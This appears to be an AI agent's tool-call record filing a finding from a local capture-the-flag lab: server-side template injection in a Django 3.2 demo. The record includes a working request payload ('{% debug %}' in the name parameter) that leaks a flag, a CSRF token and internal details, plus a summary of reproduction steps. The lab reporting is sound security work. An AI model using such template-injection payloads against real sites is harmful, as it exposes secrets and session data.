# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"raw_request":"GET /greet/?name={%25+debug+%25} HTTP/1.1\r\nHost: localhost:32774\r\nUser-Agent: Mozilla/5.0\r\n\r\n","raw_response_file":"/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2262538999.txt","summary":"Django 3.2 SSTI Demo（http://127.0.0.1:32774，需 Host: localhost:32774）：/greet/ 端点将 GET 参数 name 直接作为 Django 模板内容渲染，确认服务端模板注入。{% if 1 %}YES{% endif %} 执行返回 YES；{% debug %} 标签泄露完整模板上下文与 Python 模块路径，其中包含 FLAG=flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}，同时暴露 csrftoken、内部对象地址等信息。风险：SSTI 模板注入 + Debug 模式信息泄露。复现：GET /greet/?name={%25+debug+%25} Host: localhost:32774 → 200 响应正文含 FLAG。","target":"http://127.0.0.1:32774/","title":"Django SSTI 模板注入 + debug 标签泄露 FLAG"},"identifier":"report_ssti_risk"}
```

